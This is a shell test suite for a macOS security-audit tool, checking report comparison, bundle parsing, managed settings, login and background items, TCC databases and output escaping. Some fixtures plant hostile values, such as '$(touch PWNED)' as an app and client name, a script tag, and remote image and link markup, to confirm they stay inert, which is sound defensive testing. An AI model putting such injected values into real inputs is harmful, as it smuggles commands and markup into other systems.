( TMP="$V/p10t"; mkdir -p "$TMP"; compare_load "$V/p10old.json" )
check "1.5 P10 old file loads" [ $? -eq 0 ]
mkfix "$V/p10"; ( TMP="$V/p10.tmp"; mkdir -p "$TMP"; compare_load "$V/p10old.json"; FMTS="md html json"; OUT="$V/p10base"; DEFBASE=x
  STDOUT=0; FAILON=""; COMPARE="$V/p10old.json"; render_all "$V/p10" 2>/dev/null )
C=$V/p10.tmp/render/changes.tsv
check "1.5 P10 new: ID only in this run" grep -q $'^new\tMA-PLATFORM-015\t' "$C"
check "1.5 P10 resolved: ID only in the old run" grep -q $'^resolved\tMA-BACKUPS-001\tMEDIUM\tBackups\tgone now <script>x</script>$' "$C"
check "1.5 P10 not checked: ID listed by this run's skipped check" grep -q $'^not_checked\tMA-EVENTS-002\t' "$C"
check "1.5 P10 UUID in the old file redacted" grep -q $'^not_checked\tMA-EVENTS-002\tMEDIUM\tEvents\tnot run <UUID>$' "$C"
check "1.5 P10 kept ID is not a change" not grep -q 'MA-SHARING-026' "$C"
check "1.5 P10 malformed old ID left out" not grep -q 'dropped' "$C"
check "1.5 P10 one line per change" [ "$(grep -c . "$C")" -eq 3 ]
check "1.5 P10 Markdown section" has "$V/p10base.md" "## Changes since the previous run"
check "1.5 P10 heading names the old run" has "$V/p10base.md" "Compared with the run on mini at 2026-11-30 09:00 PST."
check "1.5 P10 hostile old text escaped in HTML" has "$V/p10base.html" 'gone now &lt;script&gt;x&lt;/script&gt;'
check "1.5 P10 JSON changes" [ "$(jx "$V/p10base.json" '[d.changes.new.length, d.changes.resolved.length, d.changes.not_checked.length].join()')" = "1,1,1" ]
cat > "$V/p10c1.json" <<'EOF'
{"schema": "macassay-report/1", "host": "mini", "date": "2026-11-30 09:00 PST", "options": {},
 "findings": [{"id": "MA-BACKUPS-002", "severity": "MEDIUM", "section": "Backups", "text": "a\u0085b\u2028c\u2029d\u009be"}]}
EOF
mkfix "$V/p10c"; ( TMP="$V/p10c.tmp"; mkdir -p "$TMP"; compare_load "$V/p10c1.json"; FMTS="json"; OUT="$V/p10cbase"; DEFBASE=x
  STDOUT=0; FAILON=""; COMPARE="$V/p10c1.json"; render_all "$V/p10c" 2>/dev/null )
check "1.5 P10 C1 controls and line separators become spaces" grep -q $'^resolved\tMA-BACKUPS-002\tMEDIUM\tBackups\ta b c d e$' "$V/p10c.tmp/render/changes.tsv"
printf '{"schema": "other/1", "findings": []}\n' > "$V/p10bad.json"
( TMP="$V/p10b"; mkdir -p "$TMP"; compare_load "$V/p10bad.json" 2>/dev/null )
check "1.5 P10 wrong schema fails" [ $? -ne 0 ]
check "1.5 P10 wrong schema exits 2 before any audit work" p17 --compare "$V/p10bad.json"
for m in --print-sudoers --install-sudoers; do check "1.5 P17 --compare with $m" p17 "$m" --compare "$V/p10old.json"; done

# P11: --fail-on. The fixture has one MEDIUM and two LOW findings.
mkfix "$V/p11"
( FAILON=medium; rfix "$V/p11" md ); check "1.5 P11 --fail-on medium exits 3" [ $? -eq 3 ]
( FAILON=high; rfix "$V/p11" md ); check "1.5 P11 --fail-on high exits 0" [ $? -eq 0 ]
printf 'MA-SHARING-026\t\tok\n' > "$V/p11.acc"
( FAILON=medium; rfix "$V/p11" md ); check "1.5 P11 accepted MEDIUM with --fail-on medium exits 0" [ $? -eq 0 ]
check "1.5 P11 bad level exits 2" p17 --fail-on severe
check "1.5 P11 empty level exits 2" p17 --fail-on ""
for m in --print-sudoers --install-sudoers; do check "1.5 P17 --fail-on with $m" p17 "$m" --fail-on high; done

# P12: bundle round trip and rejections.
mkfix "$V/p12"; write_bundle "$V/p12" > "$V/p12.b"; mkdir "$V/p12r"
check "1.5 P12 round trip succeeds" read_bundle "$V/p12.b" "$V/p12r"
for f in meta.tsv findings.tsv skipped.tsv body.md; do check "1.5 P12 $f identical" cmp -s "$V/p12/$f" "$V/p12r/$f"; done
check "1.5 P12 five lines" [ "$(wc -l < "$V/p12.b" | tr -d ' ')" -eq 5 ]
p12bad() { mkdir -p "$V/p12x"; ! read_bundle "$1" "$V/p12x"; }
{ echo "macassay-bundle 2"; tail -n +2 "$V/p12.b"; } > "$V/p12w"; check "1.5 P12 wrong first line rejected" p12bad "$V/p12w"
head -4 "$V/p12.b" > "$V/p12s"; check "1.5 P12 too few lines rejected" p12bad "$V/p12s"
{ cat "$V/p12.b"; echo; } > "$V/p12l"; check "1.5 P12 too many lines rejected" p12bad "$V/p12l"
{ head -1 "$V/p12.b"; echo 'abc$%'; tail -n +3 "$V/p12.b"; } > "$V/p12c"; check "1.5 P12 non-base64 line rejected" p12bad "$V/p12c"
{ cat "$V/p12.b"; printf 'JUNK'; } > "$V/p12j"; check "1.5 P12 trailing data without a newline rejected" p12bad "$V/p12j"
{ cat "$V/p12.b"; printf '\0'; } > "$V/p12n1"; check "1.5 P12 final NUL-only line rejected" p12bad "$V/p12n1"
{ head -1 "$V/p12.b"; sed -n 2p "$V/p12.b" | tr -d '\n'; printf '\0\n'; tail -n +3 "$V/p12.b"; } > "$V/p12n2"; check "1.5 P12 NUL after base64 text rejected" p12bad "$V/p12n2"
check "1.5 P12 only the four fixed names are written" [ -z "$(ls "$V/p12r" "$V/p12x" | grep -vxE '(meta\.tsv|findings\.tsv|skipped\.tsv|body\.md|.*:)?')" ]
# P17 (rest): --bundle with each output option, and with --host.
check "1.5 P17 --bundle with --format" p17 --bundle --format md
check "1.5 P17 --bundle with -o" p17 --bundle -o x.md
check "1.5 P17 --bundle with --stdout" p17 --bundle --stdout
check "1.5 P17 --bundle with --compare" p17 --bundle --compare "$V/p10old.json"
check "1.5 P17 --bundle with --accepted" p17 --bundle --accepted "$V/p9.txt"
check "1.5 P17 --bundle with --fail-on" p17 --bundle --fail-on high
check "1.5 P17 --bundle with --host" p17 --bundle --host example.invalid

# P13: managed settings from a fixture MANAGED_DIR.
mkdir -p "$V/mp/alice"
plist() { printf '<?xml version="1.0" encoding="UTF-8"?>\n<plist version="1.0"><dict>%s</dict></plist>\n' "$2" > "$1"; }
plist "$V/mp/com.apple.LaunchServices.plist" '<key>LSQuarantine</key><false/><key>DeviceID</key><string>SECRET_DEVICE_1234</string>'
plist "$V/mp/alice/com.apple.sharingd.plist" '<key>DiscoverableMode</key><string>Everyone</string>'
plist "$V/mp/com.apple.FindMyMac.plist" '<key>FMMEnabled</key><true/>'
( MANAGED_DIR="$V/mp"; TUSER=alice; BODY="$V/p13.md"; : > "$BODY"
  pref com.apple.LaunchServices LSQuarantine 1; printf '%s %s\n' "$PV" "$PSRC" > "$V/p13a"; pref_line "Quarantine for downloads (LSQuarantine)" "1, on"
  pref com.apple.sharingd DiscoverableMode "Contacts Only"; printf '%s %s\n' "$PV" "$PSRC" > "$V/p13b"
  pref com.apple.FindMyMac FMMEnabled ""; printf '%s %s\n' "$PV" "$PSRC" > "$V/p13c"
  pref com.apple.AssetCache Activated 0; printf '%s %s\n' "$PV" "$PSRC" > "$V/p13d"; pref_line "Content caching (AssetCache Activated)" "0, off"
  pref com.apple.TimeMachine AutoBackup ""; pref_line "Automatic backups (AutoBackup)" "1, on"
  FIND="$V/p13f"; : > "$FIND"; SECT_N=4
  pref com.apple.LaunchServices LSQuarantine 1; [ "$PV" = 0 ] && finding MA-PLATFORM-015 HIGH Platform "Quarantine is off." "$PSRC" )
check "1.5 P13 a forced false gives a finding with source managed" [ "$(cut -f2,6 "$V/p13f")" = $'MA-PLATFORM-015\tmanaged' ]
check "1.5 P13 device-level false reads 0, managed" [ "$(cat "$V/p13a")" = "0 managed" ]
check "1.5 P13 managed line" has "$V/p13.md" "- Quarantine for downloads (LSQuarantine): 0 (managed)"
check "1.5 P13 user-level key" [ "$(cat "$V/p13b")" = "Everyone managed" ]
check "1.5 P13 true reads 1" [ "$(cat "$V/p13c")" = "1 managed" ]
check "1.5 P13 no managed file keeps the local value" [ "$(cat "$V/p13d")" = "0 local" ]
check "1.5 P13 no managed file gives the 1.4 line" has "$V/p13.md" "- Content caching (AssetCache Activated): 0"
check "1.5 P13 unset and unmanaged gives the default line" has "$V/p13.md" "- Automatic backups (AutoBackup): not set (macOS default: 1, on)"
check "1.5 P13 an identifier key is never printed" hasnt "$V/p13.md" "SECRET_DEVICE"
check "1.5 P13 src_if on a managed trigger" [ "$(src_if 0 managed 0)" = managed ]
check "1.5 P13 src_if on another value" [ -z "$(src_if 1 managed 0)" ]
check "1.5 P13 src_if on a local value" [ -z "$(src_if 0 local 0)" ]
# P14 (rest): with unknown enrollment, a managed force-installed extension still gives MA-APPS-005 HIGH.
check "1.5 P14 unknown enrollment gives MA-APPS-005" [ "$(printf 'managed\tcom.google.Chrome\tabc\n' | forced_ext_finding unknown | cut -f1,2)" = $'MA-APPS-005\tHIGH' ]
check "1.5 P14 unknown enrollment text" [ "$(forced_ext_note unknown)" = " (enrollment state unknown)" ]
check "1.5 P14 unenrolled text" [ "$(forced_ext_note 0)" = ", and this Mac is not enrolled in MDM" ]

# P22: readable records a skip only for a path that exists but cannot be read.
mkdir -p "$V/p22d"; : > "$V/p22f"; chmod 000 "$V/p22f"
( SKIPS="$V/p22s"; : > "$SKIPS"
  readable "$T/none" "Find My"; echo "absent $?" > "$V/p22r"
  readable "$V/p22d" "Find My"; echo "dir $?" >> "$V/p22r"
  readable "$V/p22f" "Find My"; echo "unreadable $?" >> "$V/p22r" )
chmod 600 "$V/p22f"
check "1.5 P22 absent path passes" has "$V/p22r" "absent 0"
check "1.5 P22 readable folder passes" has "$V/p22r" "dir 0"
check "1.5 P22 unreadable file fails" has "$V/p22r" "unreadable 1"
check "1.5 P22 one skip" [ "$(grep -c . "$V/p22s")" -eq 1 ]
check "1.5 P22 skip carries the IDs" [ "$(cut -f2,4 "$V/p22s")" = $'Find My\tMA-PLATFORM-019' ]

# PM: pre-merge review fixes. Invalid and multibyte sequences are built with printf octal escapes.
UURE='[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}'
# lcg TEXT: the text field that finding writes for TEXT under a UTF-8 locale.
lcg() { ( export LC_ALL=en_US.UTF-8; FIND="$V/pm.f"; : > "$FIND"; SECT_N=4; finding MA-PLATFORM-015 LOW Platform "$1" ); LC_ALL=C cut -f4 "$V/pm.f"; }
# pmrow DIR TEXT [LABEL]: fixture DIR whose only finding has TEXT, and whose only skipped label is LABEL.
pmrow() { mkfix "$1"; printf 'LOW\tMA-PLATFORM-015\tPlatform\t%s\t4\tlocal\n' "$2" > "$1/findings.tsv"
  printf 'other\t%s\t--quick\tMA-EVENTS-001\n' "${3:-label}" > "$1/skipped.tsv"; }

# N1: an invalid byte under a UTF-8 locale must not empty the text field.
check "1.5 PM N1 finding text keeps its words after an invalid byte" [ "$(lcg "$(printf 'evil\377x')")" != "" ]
pmrow "$V/pm1" "$(lcg "$(printf 'path /tmp/evil\377x')")"; rfix "$V/pm1" "json ocsf"
check "1.5 PM N1 the finding survives render_all" [ "$(jx "$V/pm1.out.json" 'd.findings.length')" = 1 ]
check "1.5 PM N1 the finding reaches OCSF" [ "$(grep -c 'MA-PLATFORM-015' "$V/pm1.out.ocsf.jsonl")" -eq 1 ]

# T10 and T7: C1 controls and U+2028 and U+2029 become spaces.
SEPS=$(printf 'a\302\205b\342\200\250c\302\233d\342\200\251e\302\237f')
check "1.5 PM T10 clean_field replaces C1 controls and separators with spaces" [ "$(lcg "$SEPS")" = "a b c d e f" ]
pmrow "$V/pm3" "$SEPS"; rfix "$V/pm3" "json ocsf csv"
check "1.5 PM T10 clean_tsv replaces them in findings.tsv" [ "$(cut -f4 "$V/pm3.tmp/render/findings.tsv")" = "a b c d e f" ]
check "1.5 PM T10 the OCSF line has the spaces" has "$V/pm3.out.ocsf.jsonl" "a b c d e f"
check "1.5 PM T10 no C1 byte pair in OCSF" not env LC_ALL=C grep -q "$(printf '\302[\200-\237]')" "$V/pm3.out.ocsf.jsonl"
check "1.5 PM T10 no separator in OCSF" not env LC_ALL=C grep -q "$(printf '\342\200[\250\251]')" "$V/pm3.out.ocsf.jsonl"
check "1.5 PM T10 no separator in CSV" not env LC_ALL=C grep -q "$(printf '\342\200[\250\251]')" "$V/pm3.out.csv"
printf 'a\302\200b\302\237c\302\240d\n' | clean_tsv > "$V/pm3.edge"
check "1.5 PM T10 the range ends at U+009F and keeps U+00A0" [ "$(cat "$V/pm3.edge")" = "$(printf 'a b c\302\240d')" ]

# N2: a UUID split by a control or a backtick must not be rebuilt by clean_tsv.
SPLIT1="ABCDEF01-2345-6789-abcd-ef01$(printf '\001')23456789"; SPLIT2='ABCDEF01-2345-6789-abcd-ef01`23456789'
pmrow "$V/pm2" "x $SPLIT1 y $SPLIT2 z" "lab $SPLIT1 $SPLIT2"
rfix "$V/pm2" "md html json csv ocsf"
check "1.5 PM N2 the split-UUID finding survives" [ "$(jx "$V/pm2.out.json" 'd.findings.length')" = 1 ]
check "1.5 PM N2 the skipped label survives" [ "$(jx "$V/pm2.out.json" 'd.skipped.length')" = 1 ]
for f in "$V"/pm2.out.*; do check "1.5 PM N2 no whole UUID in ${f##*/}" not grep -qE "$UURE" "$f"; done
check "1.5 PM N2 the limitations hold no whole UUID" not grep -qE "$UURE" "$V/pm2.tmp/render/limits.txt"

# N3: a JSON escape in the --compare file must not carry a UUID into the Changes lists.
cat > "$V/pm4old.json" <<'EOT'
{"schema": "macassay-report/1", "host": "mini1111111\u0031-2222-3333-4444-555555555555", "date": "2026-11-30 09:00 PST", "options": {},
 "findings": [{"id": "MA-BACKUPS-003", "severity": "MEDIUM", "section": "Backups", "text": "gone 1111111\u0031-2222-3333-4444-555555555555 and AAAAAAA\u0041-BBBB-CCCC-DDDD-EEEEEEEEEEEE end"}]}
EOT
mkfix "$V/pm4"; ( TMP="$V/pm4.tmp"; mkdir -p "$TMP"; compare_load "$V/pm4old.json"; FMTS="md html json"; OUT="$V/pm4base"; DEFBASE=x
  STDOUT=0; FAILON=""; COMPARE="$V/pm4old.json"; render_all "$V/pm4" 2>/dev/null )
check "1.5 PM N3 the resolved finding is listed" grep -q $'^resolved\tMA-BACKUPS-003\t' "$V/pm4.tmp/render/changes.tsv"
check "1.5 PM N3 the escaped UUID becomes a marker" grep -q $'\tgone <UUID> and <UUID> end$' "$V/pm4.tmp/render/changes.tsv"
for f in "$V"/pm4base.*; do check "1.5 PM N3 no whole UUID in ${f##*/}" not grep -qE "$UURE" "$f"; done
check "1.5 PM N3 no whole UUID in compare.tsv" not grep -qE "$UURE" "$V/pm4.tmp/render/compare.tsv"

# ---------- 1.5.1 ----------
W="$T/v151"; mkdir -p "$W"
# V1: login items one folder below the root, including a hidden folder; nested bundle plists are not launchd plists.
A="$W/apps"
# shellcheck disable=SC2016  # the literal $(...) is the hostile name under test
H='$(touch PWNED)'
mkdir -p "$A/Top.app/Contents/Library/LoginItems/H1.app" "$A/Vendor/V.app/Contents/Library/LoginItems/H2.app" \
  "$A/.hide/X.app/Contents/Library/LoginItems/H3.app" "$A/Vendor/V.app/Contents/Library/LaunchAgents" \
  "$A/Vendor/V.app/Contents/Library/LaunchDaemons" "$A/Z.app/Contents/Library/LaunchAgents/U.app/Contents" \
  "$A/-o $H.app/Contents/Library/LoginItems/H4.app" "$A/W.app/Contents/Library/LaunchAgents/sub"
touch "$A/Vendor/V.app/Contents/Library/LaunchAgents/a.plist" "$A/Vendor/V.app/Contents/Library/LaunchDaemons/d.plist" \
  "$A/Z.app/Contents/Library/LaunchAgents/U.app/Contents/Info.plist" "$A/W.app/Contents/Library/LaunchAgents/sub/x.plist"
app_login_items "$A" > "$W/v1"
check "1.5.1 V1 app directly under the root" grep -qxF "$A/Top.app/Contents/Library/LoginItems/H1.app" "$W/v1"
check "1.5.1 V1 app in a vendor folder" grep -qxF "$A/Vendor/V.app/Contents/Library/LoginItems/H2.app" "$W/v1"
check "1.5.1 V1 app in a hidden folder" grep -qxF "$A/.hide/X.app/Contents/Library/LoginItems/H3.app" "$W/v1"
check "1.5.1 V1 hidden folder is an unusual path" unusual_path "$A/.hide/X.app"
check "1.5.1 V1 launch agent plist" grep -qxF "$A/Vendor/V.app/Contents/Library/LaunchAgents/a.plist" "$W/v1"
check "1.5.1 V1 launch daemon plist" grep -qxF "$A/Vendor/V.app/Contents/Library/LaunchDaemons/d.plist" "$W/v1"
check "1.5.1 V1 nested bundle Info.plist skipped" not grep -qF "U.app/Contents/Info.plist" "$W/v1"
check "1.5.1 V1 plist in a subfolder of LaunchAgents skipped" not grep -qF "LaunchAgents/sub/x.plist" "$W/v1"
check "1.5.1 V1 hostile app name listed unchanged" grep -qxF "$A/-o $H.app/Contents/Library/LoginItems/H4.app" "$W/v1"
check "1.5.1 V1 hostile app name not run" not [ -e PWNED ]

# V2: one line per background item, merged across accounts; Apple and developer rows left out.
cat > "$W/btm" <<'EOT'
========================
 Records for UID 501 : 00000000-0000-0000-0000-000000000000
========================

 Items:

 #1:
                 UUID: 11111111-1111-1111-1111-111111111111
                 Name: Helper
       Developer Name: (null)
                 Type: legacy daemon (0x10010)
          Disposition: [enabled, allowed, notified] (0xb)
           Identifier: 16.com.example.helper
                  URL: /Library/LaunchDaemons/com.example.helper.plist
      Executable Path: /Library/PrivilegedHelperTools/com.example.helper

 #2:
                 Name: tftpd
                 Type: legacy daemon (0x10010)
          Disposition: [enabled, allowed, notified] (0xb)
           Identifier: 16.com.apple.tftpd
                  URL: /Library/LaunchDaemons/tftp.plist
      Executable Path: /usr/libexec/tftpd

 #3:
                 Name: Example Inc.
                 Type: developer (0x20)
          Disposition: [disabled, allowed, not notified] (0x2)
           Identifier: Example Inc.
                  URL: (null)

 #4:
                 Name: Viewer
                 Type: app (0x2)
          Disposition: [disabled, allowed, not notified] (0x2)
           Identifier: 2.com.example.viewer
                  URL: file:///Applications/Viewer.app/
  Embedded Item Identifiers:
    #1: 16.com.example.viewer.agent

========================
 Records for UID 502 : 00000000-0000-0000-0000-000000000001
========================

 Items:

 #1:
                 Name: Helper
                 Type: legacy daemon (0x10010)
          Disposition: [disabled, allowed, notified] (0xa)
           Identifier: 16.com.example.helper
                  URL: /Library/LaunchDaemons/com.example.helper.plist
      Executable Path: /Library/PrivilegedHelperTools/com.example.helper

 #2:
                 Name: Viewer
                 Type: app (0x2)
          Disposition: [disabled, allowed, not notified] (0x2)
           Identifier: 2.com.example.viewer
                  URL: file:///Applications/Viewer.app/
EOT
# The sig stub signs nothing as Apple; a legacy item is never left out (1.5.5 Change 3).
# shellcheck disable=SC2329  # btm_report calls this stub in place of the real sig
( sig() { echo missing; }; btm_items < "$W/btm" | btm_report "$W/v2btx" > "$W/v2" )
check "1.5.1 V2 item in two accounts merges dispositions" grep -qxF "legacy daemon | Helper | /Library/PrivilegedHelperTools/com.example.helper | enabled/disabled" "$W/v2"
check "1.5.1 V2 item with only a URL shows the URL" grep -qxF "app | Viewer | file:///Applications/Viewer.app/ | disabled" "$W/v2"
check "1.5.1 V2 one line per item" [ "$(wc -l < "$W/v2" | tr -d ' ')" = 3 ]
check "1.5.1 V2 legacy Apple item shown" grep -qxF "legacy daemon | tftpd | /usr/libexec/tftpd | enabled" "$W/v2"
check "1.5.1 V2 developer row left out" not grep -qF "Example Inc." "$W/v2"

# V3: the outbound check tells hidden sockets from no outbound connection.
printf 'Active Internet connections (including servers)\nProto Recv-Q Send-Q  Local Address          Foreign Address        (state)\n' > "$W/net0"
printf 'Active Internet connections (including servers)\ntcp4       0      0  *.22                   *.*                    LISTEN\n' > "$W/net1"
check "1.5.1 V3 no TCP line means hidden sockets" not tcp_listed < "$W/net0"
check "1.5.1 V3 a listener counts as a listed socket" tcp_listed < "$W/net1"
check "1.5.1 V3 the skip label has a row" quiet skip_row "Outbound connections"

# V4: .gitignore covers every report format.
if git rev-parse --is-inside-work-tree >/dev/null 2>&1; then
  for f in $(check_formats "md json ocsf html csv"); do
    check "1.5.1 V4 .gitignore covers $f reports" git check-ignore -q "macassay-host-20261127-1200$(fmt_ext "$f")"; done
else echo "skip V4: not in a git repo"; fi

# ---------- 1.5.2 ----------
X="$T/v152"; mkdir -p "$X"
# W1: ios_app trusts Apple's App Store signature for iPhone apps, never the path alone.
CS_RC=0
# shellcheck disable=SC2329  # ios_app calls this stub in place of the real codesign
codesign() { printf '%s\n' "$@" > "$X/cs.args"; return "$CS_RC"; }
WP="/private/var/folders/aa/bb/X/U/d/Wrapper/App.app/App"
check "1.5.2 W1 signed iPhone app in a Wrapper" ios_app "$WP"
check "1.5.2 W1 codesign got --verify" grep -qxF -- --verify "$X/cs.args"
check "1.5.2 W1 codesign got --ignore-resources" grep -qxF -- --ignore-resources "$X/cs.args"
check "1.5.2 W1 codesign got the requirement" grep -qxF -- '-R=anchor apple generic and certificate leaf[subject.CN] = "Apple iPhone OS Application Signing"' "$X/cs.args"
CS_RC=3
check "1.5.2 W1 other signature in a Wrapper fails" not ios_app "$WP"
rm -f "$X/cs.args"; CS_RC=0
check "1.5.2 W1 path without a Wrapper fails" not ios_app "/private/var/folders/aa/bb/T/tool"
check "1.5.2 W1 codesign not called without a Wrapper" [ ! -e "$X/cs.args" ]
unset -f codesign

# W2: tcc_report on fixture databases; the query's status decides the skip.
mkdb() { rm -f "$1"; sqlite3 "$1" "create table access (service text, client text, auth_value integer); $2" >/dev/null; }
tccrun() { ( BODY="$X/$1.body"; SKIPS="$X/$1.skips"; : > "$BODY"; : > "$SKIPS"; tcc_report "$2" "$3" ); }
mkdb "$X/sys.db" "insert into access values ('kTCCServiceSystemPolicyAllFiles','com.example.granted',2), ('kTCCServiceSystemPolicyAllFiles','com.example.denied',0), ('kTCCServiceAccessibility','x\`y\$(touch PWNED)',2);"
mkdb "$X/usr.db" "insert into access values ('kTCCServiceMicrophone','com.example.mic',2);"
tccrun ok "$X/sys.db" "$X/usr.db"
check "1.5.2 W2 granted Full Disk Access listed" has "$X/ok.body" "kTCCServiceSystemPolicyAllFiles|com.example.granted"
check "1.5.2 W2 denied grant not listed" hasnt "$X/ok.body" "com.example.denied"
check "1.5.2 W2 user database grant listed" has "$X/ok.body" "kTCCServiceMicrophone|com.example.mic"
check "1.5.2 W2 no skip when both read" [ ! -s "$X/ok.skips" ]
# shellcheck disable=SC2016  # the literal $(...) is the hostile client name under test
check "1.5.2 W2 hostile client name inside the code block" has "$X/ok.body" 'x`y$(touch PWNED)'
check "1.5.2 W2 hostile client name not run" not [ -e PWNED ]
tccrun nouser "$X/sys.db" "$X/missing.db"
check "1.5.2 W2 missing user database skip" grep -q $'\tPrivacy permissions (user TCC database)\tnot at ~/Library/Application Support/com.apple.TCC; newer macOS keeps it in a protected location\t' "$X/nouser.skips"
check "1.5.2 W2 missing user database body line" has "$X/nouser.body" "- Privacy permissions (user database): skipped (not at"
cp "$X/sys.db" "$X/locked.db"; chmod 000 "$X/locked.db"
tccrun locked "$X/locked.db" "$X/usr.db"
check "1.5.2 W2 unreadable system database skip" grep -q $'\tPrivacy permissions (system TCC database)\tnot readable, or the database format changed; needs Full Disk Access' "$X/locked.skips"
check "1.5.2 W2 unreadable system database body line" has "$X/locked.body" "- Privacy permissions (system database): skipped ("
chmod 600 "$X/locked.db"
rm -f "$X/notable.db"; sqlite3 "$X/notable.db" "create table other (a);" >/dev/null
tccrun notable "$X/notable.db" "$X/usr.db"
check "1.5.2 W2 changed format records a skip" grep -q $'\tPrivacy permissions (system TCC database)\t' "$X/notable.skips"
check "1.5.2 W2 changed format does not read none" hasnt "$X/notable.body" "(system database): none"

# Version 1.5.3 cases: Markdown escaping (E) and report permissions (W). H holds a remote image, raw HTML, a link,
# and an escaped bracket, which Markdown must show as text.
X3="$T/v153"; mkdir -p "$X3"
H='![x](http://host.invalid/a.png) <img src=http://host.invalid/b> [l](http://host.invalid/c) \[ end'
HM='!\[x\](http://host.invalid/a.png) \<img src=http://host.invalid/b> \[l\](http://host.invalid/c) \\\[ end'
HH='![x](http://host.invalid/a.png) &lt;img src=http://host.invalid/b&gt; [l](http://host.invalid/c) \[ end'
mkfix "$X3/e"; printf 'HIGH\tMA-PERSISTENCE-001\tPersistence\t%s\t13\tlocal\n' "$H" >> "$X3/e/findings.tsv"
printf '%s\n' '' '## 13. Persistence' '' "- Program: $(mdesc "$H")" "- Path: \`$(mdcode "$H")\`" "**Account $(mdesc "$H")**" >> "$X3/e/body.md"
printf 'MA-SHARING-026   # %s\n' "$H" > "$X3/e.txt"; ( TMP="$X3/etmp"; mkdir -p "$TMP"; load_accepted "$X3/e.txt" ) > "$X3/e.acc"
rfix "$X3/e" "md html json csv ocsf"
check "1.5.3 E1 render succeeds" [ $? -eq 0 ]
E3MD="$X3/e.out.md"
check "1.5.3 E1 finding text escaped in the table" has "$E3MD" "| HIGH | MA-PERSISTENCE-001 | Persistence | $HM |"
check "1.5.3 E2 no unescaped bracket or angle in the findings table" [ -z "$(grep '^| HIGH | MA-PERSISTENCE-001' "$E3MD" | grep -E '(^|[^\\])[[<]')" ]
check "1.5.3 E3 mdesc escapes a list item" has "$E3MD" "- Program: $HM"
check "1.5.3 E4 mdcode adds no backslash" has "$E3MD" "- Path: \`$H\`"
check "1.5.3 E5 accepted-risk reason escaped" grep -qF "| $HM |" <(grep '^| LOW | MA-SHARING-026' "$E3MD")
mkdir -p "$X3/c"; printf '%s\n' $'host\tm[x](http://host.invalid/h)' $'date\t2026-11-27' $'options\tquick=0 offline=0 skip-du=0' > "$X3/c/compare.tsv"
printf 'new\tMA-PERSISTENCE-001\tHIGH\tPersistence\t%s\n' "$H" > "$X3/c/changes.tsv"
# shellcheck disable=SC2034  # md_changes in macassay reads these
( M_QUICK=0; M_OFFLINE=0; M_SKIPDU=0; md_changes "$X3/c" ) > "$X3/c.md"
check "1.5.3 E6 change line escaped" has "$X3/c.md" "- HIGH MA-PERSISTENCE-001: $HM"
check "1.5.3 E6 old host name escaped" has "$X3/c.md" 'Compared with the run on m\[x\](http://host.invalid/h) at 2026-11-27.'
E3H="$X3/e.out.html"
check "1.5.3 E7 HTML body list item shows the original text" has "$E3H" "<li>Program: $HH</li>"
check "1.5.3 E7 HTML bold line shows the original text" has "$E3H" "<p><strong>Account $HH</strong></p>"
check "1.5.3 E7 HTML has no image or outside link element" [ -z "$(grep -E '<img|<a href="[^#]' "$E3H")" ]
check "1.5.3 E8 JSON finding text unchanged" has "$X3/e.out.json" '![x](http://host.invalid/a.png) <img src=http://host.invalid/b> [l](http://host.invalid/c) \\[ end'
check "1.5.3 E8 CSV finding text unchanged" has "$X3/e.out.csv" "\"$H\""
check "1.5.3 E8 OCSF finding text unchanged" has "$X3/e.out.ocsf.jsonl" '![x](http://host.invalid/a.png) <img'
check "1.5.3 E8 no Markdown escape in JSON" hasnt "$X3/e.out.json" '!\\['
# E9: data without the four characters renders the same Markdown and HTML as release 1.5.2.
if git rev-parse -q --verify 'refs/tags/v1.5.2' >/dev/null 2>&1 && git show v1.5.2:macassay > "$X3/old.sh" 2>/dev/null; then
  mkfix "$X3/n"; printf '%s\n' $'MEDIUM\tMA-SHARING-026\tSharing\tRemote tool "q" (x) & y: caf\303\251\t6\tlocal' > "$X3/n/findings.tsv"
  # shellcheck disable=SC2016  # literal Markdown code spans, not command substitutions
  printf '%s\n' '' '## 6. Sharing and remote access' '' '- AirDrop: off (managed)' '**Account alice** (`/Users/alice`)' \
    '| `*.22` | `/sbin/launchd` | 1 | Apple | 000 |' '' '```text' 'plain block' '```' > "$X3/n/body.md"
  cp -R "$X3/n" "$X3/n2"; rfix "$X3/n" "md html"
  # shellcheck disable=SC1091,SC2034  # the 1.5.2 script reads MACASSAY_LIB; it is extracted at run time
  ( MACASSAY_LIB=1; . "$X3/old.sh"; rfix "$X3/n2" "md html" )
  check "1.5.3 E9 Markdown matches 1.5.2" cmp -s "$X3/n.out.md" "$X3/n2.out.md"
  check "1.5.3 E9 HTML matches 1.5.2" cmp -s "$X3/n.out.html" "$X3/n2.out.html"
else echo "skip 1.5.3 E9: no v1.5.2 tag"; fi
# E11: the limitations list escapes in Markdown and shows the original text in HTML. E12: skip_reason escapes.
mkfix "$X3/l"; printf 'other\tlabel [x](http://host.invalid/l) <b> \\[\treason\t\n' > "$X3/l/skipped.tsv"; rfix "$X3/l" "md html json"
check "1.5.3 E11 limitations escaped in Markdown" has "$X3/l.out.md" '- Skipped: label \[x\](http://host.invalid/l) \<b> \\\[ (reason)'
check "1.5.3 E11 limitations show the original text in HTML" has "$X3/l.out.html" '<li>Skipped: label [x](http://host.invalid/l) &lt;b&gt; \[ (reason)</li>'
check "1.5.3 E11 limitations unchanged in JSON" has "$X3/l.out.json" 'Skipped: label [x](http://host.invalid/l) <b> \\[ (reason)'
printf 'other\tE12 label\t%s\t\n' "$H" > "$X3/e12.tsv"
check "1.5.3 E12 skip_reason escapes" [ "$(SKIPS="$X3/e12.tsv" skip_reason "E12 label")" = "$HM" ]
# W: report permissions. A new file and an overwritten 0644 file both end up 0600; standard output writes no file.
mkfix "$X3/w"; rfix "$X3/w" md "$X3/w-new.md"
check "1.5.3 W1 new report is 0600" [ "$(stat -f %Lp "$X3/w-new.md")" = 600 ]
( umask 022; echo PREVIOUS-REPORT > "$X3/w-old.md" ); chmod 644 "$X3/w-old.md"; rfix "$X3/w" md "$X3/w-old.md"
check "1.5.3 W2 overwritten report is 0600" [ "$(stat -f %Lp "$X3/w-old.md")" = 600 ]
check "1.5.3 W2 overwritten report has the new content" hasnt "$X3/w-old.md" "PREVIOUS-REPORT"
rfix "$X3/w" "md json" "$X3/w-two"
check "1.5.3 W3 both formats are 0600" [ "$(stat -f %Lp "$X3/w-two.md")$(stat -f %Lp "$X3/w-two.json")" = 600600 ]
